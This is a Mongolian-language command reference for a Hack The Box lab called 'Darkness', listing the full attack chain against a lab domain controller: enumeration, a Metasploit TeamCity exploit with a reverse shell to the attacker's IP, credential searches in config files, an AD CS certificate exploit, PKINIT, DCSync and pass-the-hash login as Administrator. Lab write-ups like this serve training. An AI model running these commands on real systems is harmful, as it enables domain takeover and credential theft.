# Hack The Box — Darkness
## Ашигласан командуудын тусдаа жагсаалт

Үндсэн алхамчилсан тайлбар: [Darkness_HTB_Writeup_MN.md](Darkness_HTB_Writeup_MN.md). Кодын helper-үүд: [code/README.md](code/README.md).


Энэ файл нь `Darkness_HTB_Writeup_MN.md` тайланд ашигласан командуудыг үе шат, ажиллуулах орчин, зорилгоор нь ангилсан лавлах юм. Командуудыг Kali Zsh, Metasploit console, Windows CMD shell гэсэн орчноор нь ялгав.

> **Орчны хувьсагч ба нууц мэдээлэл:**
> - Эцсийн target: `10.129.68.79`
> - Kali VPN IP: `10.10.14.222` (`tun0`)
> - Domain: `DARKNESS.HTB`
> - Hostname: `DC01`
> - Password болон NTLM hash-уудыг энд зориуд оруулаагүй. `$PASS`, `$DC01_NT`, `$ADMIN_NT` зэрэг хувьсагчид локал терминалдаа утгаа оруулна.
> - Administrator WinRM болон `root.txt` уншилт 2026-12-15-ны шинэ screenshot-аар баталгаажсан; эх screenshot-ууд `images/m1/10_winrm_administrator_auth.png` болон `images/m1/11_root_flag_read.png` нэртэй.

---

## 1. Kali Linux — network ба target шалгалт

### 1.1 `/etc/hosts` тохируулах

```bash
sudo sed -i -E '/(^|[[:space:]])(darkness\.htb|dc01\.darkness\.htb|devops-portal\.darkness\.htb)([[:space:]]|$)/Id' /etc/hosts

echo "10.129.68.79 dc01.darkness.htb darkness.htb devops-portal.darkness.htb" | sudo tee -a /etc/hosts

getent hosts darkness.htb
getent hosts dc01.darkness.htb
getent hosts devops-portal.darkness.htb
```

Тайлбар: `/I` нь `sed`-д case-insensitive match хийлгэнэ. Өмнөх hosts бичлэгт `Darkness.htb` гэж том үсгээр үлдсэн мөр давхар IP resolution үүсгэж байсан тул case-insensitive байдлаар цэвэрлэсэн.

### 1.2 VPN interface болон route

```bash
ip -4 addr show tun0
ip -br -4 addr | grep tun
ip route get 10.129.68.79
```

### 1.3 TCP port scan

Эхний богино scan:

```bash
nmap -Pn -p 80,88,135,139,389,445,5985,636,3268 10.129.68.79
```

Service/version болон default NSE scan:

```bash
nmap -Pn -sC -sV -p 80,88,135,139,389,445,5985,636,3268 \
  10.129.68.79 -oN darkness-enum.txt
```

Бүх TCP портын scan:

```bash
sudo nmap -Pn -n -p- -T4 --min-rate 1000 \
  10.129.68.79 -oN darkness-allports.txt
```

Анхны IP зөрсөн үед хийгдсэн scan (эцсийн target биш):

```bash
nmap -Pn -p 80,88,135,139,389,445,5985,636,3268 10.129.68.77
```

> `10.129.68.77` болон `10.129.68.79`-ийг андуурч scan хийсэн. Эцсийн solve-д `10.129.68.79` ашигласан.

---

## 2. Kali Linux — HTTP, SMB, LDAP enumeration

### 2.1 Web болон TeamCity virtual host

```bash
curl -i http://darkness.htb/

curl -i --resolve devops-portal.darkness.htb:80:10.129.68.79 \
  http://devops-portal.darkness.htb/
```

TeamCity REST endpoint:

```bash
curl -sS -i --resolve devops-portal.darkness.htb:80:10.129.68.79 \
  http://devops-portal.darkness.htb/app/rest/server
```

TeamCity version:

```bash
curl -sS --resolve devops-portal.darkness.htb:80:10.129.68.79 \
  http://devops-portal.darkness.htb/login.html \
  | grep -iE 'version|build|teamcity|2026'
```

### 2.2 Anonymous SMB

```bash
smbclient -N -L //10.129.68.79/
```

### 2.3 LDAP RootDSE

```bash
ldapsearch -x -H ldap://10.129.68.79 \
  -s base -b "" defaultNamingContext namingContexts dnsHostName
```

### 2.4 LDAP-аар хэрэглэгчийн credential шалгах

Zsh дээр password-ийг нууж унших:

```zsh
read -r -s "PASS?l.dustiness password: "
```

Variable хоосон эсэхийг шалгах:

```zsh
if [[ -n "${PASS:-}" ]]; then
    echo "PASS is set"
    echo "Length: ${#PASS}"
else
    echo "PASS is empty"
fi
```

LDAP authentication:

```bash
nxc ldap 10.129.68.79 -d DARKNESS -u l.dustiness -p "$PASS"
```

> Өмнөх `read -rs PASS` нь Zsh-д тохироогүй (`read: -p: no coprocess`); дээрх Zsh хэлбэрээр уншсан.

### 2.5 SMB credential шалгах үеийн туршилт

```bash
nxc smb 10.129.68.79 -d DARKNESS -u l.dustiness -p "$PASS" --timeout 15
```

Холболтын port шалгах:

```bash
nc -vz -w 5 10.129.68.79 445
nmap -Pn -n -p 445 10.129.68.79
```

Энэ үеийн SMB/NetBIOS шалгалт timeout өгсөн тул хэрэглэгчийн нууц үгийг LDAP-аар баталгаажуулсан.

---

## 3. Metasploit — TeamCity RCE

Metasploit эхлүүлэх:

```text
msfconsole -q
```

Module хайх:

```text
search cve:2026-63077
```

Module болон тохиргоо:

```text
use exploit/multi/http/jetbrains_teamcity_rce_cve_2026_63077
set RHOSTS 10.129.68.79
set RPORT 80
set VHOST devops-portal.darkness.htb
set TARGET 0
set PAYLOAD java/jsp_shell_reverse_tcp
set LHOST 10.10.14.222
set LPORT 4444
show options
check
run
```

Shell авсны дараах Windows CMD шалгалт:

```cmd
whoami
hostname
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
```

Батлагдсан shell identity: `darkness\svc_teamcity`, host `DC01`.

---

## 4. Windows CMD — TeamCity / хэрэглэгч / AD CS enumeration

Эдгээр командууд `C:\TeamCity\bin>` гэсэн Windows reverse shell дээр ажилласан.

### 4.1 `l.dustiness` хэрэглэгчийн мэдээлэл

```cmd
net user l.dustiness /domain
```

### 4.2 TeamCity project болон build configuration-ийн файл жагсаах

```cmd
dir /s /b "C:\ProgramData\JetBrains\TeamCity\config\projects\PlatformEngineering"

dir /a "C:\ProgramData\JetBrains\TeamCity\config\projects"

dir /a "C:\ProgramData\JetBrains\TeamCity\system"

dir /a "C:\TeamCity\buildAgent\conf"
```

Database/auth configuration-ийг шалгасан:

```cmd
type "C:\ProgramData\JetBrains\TeamCity\config\database.properties"
type "C:\ProgramData\JetBrains\TeamCity\config\auth-config.xml"
type "C:\ProgramData\JetBrains\TeamCity\config\ntlm-config.properties"
```

TeamCity system database script дотроос password/token/secret/credential гэсэн үг хайсан:

```cmd
findstr /i /n "password token secret credential" "C:\ProgramData\JetBrains\TeamCity\system\buildserver.script"
```

> TeamCity `secure:` secret-ийн decrypt хийх яг скрипт болон encryption key гаргаж авсан бүх командыг ярианы хадгалагдсан логт бүрэн үлдээгүй. Иймээс энэ Commands файлд зохиомол decrypt код оруулаагүй. Харин decrypt-ийн баталгаажсан эцсийн утгыг үндсэн тайланд нууцалж тэмдэглэсэн.

### 4.3 AD CS CA registry settings

```cmd
certutil -getreg policy\EditFlags
certutil -getreg CA\CAType
reg query "HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration" /s /v EditFlags
```

### 4.4 CA object, certificate template, quota

```cmd
certutil -ADCA
certutil -CATemplates -config "DC01\DARKNESS-CA"
certutil -dsTemplate Machine
certutil -cainfo
```

`certutil -CATemplates` дээр `Access is denied` гарсан ч CA template жагсаалт `certutil -ADCA`-д харагдсан. Template properties-ийг `certutil -dsTemplate Machine` ашиглан авсан.

MachineAccountQuota-г PowerShell/ADSI-ээр шалгах:

```cmd
powershell -NoProfile -Command "$d = [ADSI]'LDAP://DC=DARKNESS,DC=HTB'; $d.Properties['ms-DS-MachineAccountQuota'].Value"
```

Хүлээж авсан утга: `10`.

---

## 5. Kali Linux — CertiGhost PoC

### 5.1 Repository татах, virtual environment

```bash
cd ~/Downloads

git clone https://github.com/aniqfakhrul/CVE-2026-54121.git
cd CVE-2026-54121

python3 -m venv .venv
source .venv/bin/activate

python -m pip install --upgrade pip

python -m pip install \
  git+https://github.com/fortra/impacket.git \
  cryptography pyasn1 asn1crypto pycryptodome dnspython
```

CLI help:

```bash
python certighost.py --help
```

### 5.2 Listener port шалгах

```bash
sudo ss -lntp | grep -E ':(389|445)\b' || echo "389 and 445 are free"
```

### 5.3 CertiGhost ажиллуулах

Password-ийг `getpass`-аар асууж, command history-д plaintext хэлбэрээр оруулахгүй:

```bash
sudo .venv/bin/python -c '
import getpass, runpy, sys

password = getpass.getpass("DARKNESS\\l.dustiness password: ")

sys.argv = [
    "certighost.py",
    "-d", "DARKNESS.HTB",
    "-u", "l.dustiness",
    "-p", password,
    "--dc-ip", "10.129.68.79",
    "--ca-ip", "10.129.68.79",
    "--ca", "DARKNESS-CA",
    "--listener", "10.10.14.222",
    "--target-san", "DC01$",
    "--template", "Machine",
    "--debug"
]

runpy.run_path("certighost.py", run_name="__main__")
'
```

PoC-ийн чухал амжилтын marker:

```text
SAMR succeeded
CR_DISP_ISSUED
Saved: dc01.pfx
```

Эхний LDAPS computer creation fallback хийсэн нь алдаа биш: PoC дараа нь SAMR-ээр computer object үүсгэж үргэлжлүүлсэн.

---

## 6. Kali Linux — Kerberos цаг тохируулах ба PFX-ээс PKINIT хийх

### 6.1 NTP tool суулгах, offset шалгах

```bash
command -v ntpdate
sudo apt install -y ntpsec-ntpdate
sudo ntpdate -q 10.129.68.79
```

### 6.2 Kali системийн цагийг DC-тэй тааруулах

```bash
sudo timedatectl set-ntp false
sudo ntpdate -u 10.129.68.79
date -u
```

### 6.3 Сертификатын файл шалгах

```bash
ls -lh dc01.pfx
```

### 6.4 Одоо байгаа PFX-ээр PKINIT дахин ажиллуулах

```bash
python - <<'PY'
from pathlib import Path
import certighost

pfx = Path("dc01.pfx")
if not pfx.is_file():
    raise SystemExit("dc01.pfx not found")

certighost.DEBUG = True

nt_h, lm_h, ccname = certighost.pkinit_and_hash(
    pfx.read_bytes(),
    "dc01$",
    "DARKNESS.HTB",
    "10.129.68.79"
)

print("NT hash:", nt_h)
print("LM hash:", lm_h)
print("CCache:", ccname)
PY
```

Батлагдсан үр дүн: NT hash үүссэн, `dc01.ccache` хадгалагдсан. Энэ файл/private key-ийг бусдад дамжуулахгүй.

---

## 7. Kali Linux — DC01$ authentication ба DCSync

### 7.1 DC01$ SMB authentication

Hash-ийг локал variable болгон оруул. Утгыг энэ файлд зориуд үлдээгээгүй:

```zsh
read -r -s "DC01_NT?DC01$ NT hash: "
```

```bash
nxc smb 10.129.68.79 -d DARKNESS -u 'DC01$' -H "$DC01_NT"
```

### 7.2 Impacket executable байрлалыг олох

```bash
command -v impacket-secretsdump
```

Энэ орчинд executable `/usr/bin/impacket-secretsdump` байсан. `.venv/bin/impacket-secretsdump` гэсэн path байхгүй байсан.

### 7.3 Administrator account-ийн DCSync

```bash
impacket-secretsdump \
  -just-dc-user Administrator \
  -hashes "aad3b435b51404eeaad3b435b51404ee:${DC01_NT}" \
  'DARKNESS.HTB/DC01$@10.129.68.79'
```

Амжилтын marker:

```text
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:LM_HASH:NT_HASH:::
[*] Cleaning up...
```

Энэ тайлангийн нийтэд зориулсан хувилбарт Administrator NT hash redacted. Локал shell-д hash-ийг оруулахдаа дараах байдлаар нууцаар оруул:

```zsh
read -r -s "ADMIN_NT?Administrator NT hash: "
```

---

## 8. Administrator WinRM ба root.txt — амжилттай баталгаажсан

Administrator WinRM authentication:

```bash
nxc winrm 10.129.68.79 -d DARKNESS -u Administrator -H "$ADMIN_NT"
```

Evil-WinRM shell:

```bash
evil-winrm -i 10.129.68.79 -u Administrator -H "$ADMIN_NT"
```

Windows shell дотор:

```powershell
whoami
Get-Content C:\Users\Administrator\Desktop\root.txt
```

Хэрэглэгчийн нэмсэн screenshot дээр дээрх хоёр команд амжилттай ажилласан нь баталгаажсан. `whoami` нь `darkness\administrator` гэж гарч, `Get-Content` root flag-ийг буцаасан. NTLM hash-ийг энэ лавлахад бичээгүй; локал shell-д нууцаар оруулна.

---

## 9. System / session troubleshooting-д ашигласан командууд

Kali дээрх процесс, network session, logged-in user, history шалгах:

```bash
pgrep -af 'msfconsole|openvpn|ssh|socat|nc|xfreerdp'
ss -tpna
who
w
tail -n 40 ~/.zsh_history
```

OpenVPN process шалгах:

```bash
pgrep -af openvpn
```

---

## 10. Командын төлөвийн хураангуй

| Үе шат | Гол команд / хэрэгсэл | Үр дүн |
|---|---|---|
| Target mapping | `sed`, `tee`, `getent` | `.79` IP зөв resolve болсон |
| Recon | `nmap` | IIS, AD services, dynamic RPC; 1433 нээлттэй биш |
| Web | `curl` | TeamCity 2026.1.2 илэрсэн |
| Foothold | Metasploit CVE-2026-63077 | `darkness\svc_teamcity` shell |
| Credential | `nxc ldap` | `l.dustiness` LDAP authentication амжилттай |
| AD CS enum | `certutil`, PowerShell ADSI | Enterprise CA, chase flag, Machine template, MAQ 10 |
| CertiGhost | `certighost.py` | `dc01.pfx` issued |
| PKINIT | `ntpdate`, Python `pkinit_and_hash()` | `DC01$` hash ба `dc01.ccache` |
| DCSync | `nxc smb`, `impacket-secretsdump` | Administrator NT hash авсан |
| Final flag | `evil-winrm`, `whoami`, `Get-Content` | Administrator shell ба root.txt уншилт амжилттай |

---

## 11. Санамж

1. Энэ бол HTB-ийн зөвшөөрөгдсөн лабораторийн хүрээнд цуглуулсан командын reference.
2. Password, NTLM hash, PFX private key, Kerberos ccache-г тайлангийн нийтэд түгээх хувилбарт оруулахгүй.
3. Kali-ийн system time-г NTP-ээр тааруулсны дараа локал цагийн sync тохиргоогоо шаардлагатай бол сэргээ.
4. `images/m1/10_winrm_administrator_auth.png` болон `11_root_flag_read.png` нь эцсийн WinRM/root.txt амжилтын эх screenshot; NTLM hash дарж нууцалсан.
5. TeamCity secret decrypt-ийн дундах яг script/key логт үлдээгүй учраас таамгаар нөхөөгүй.

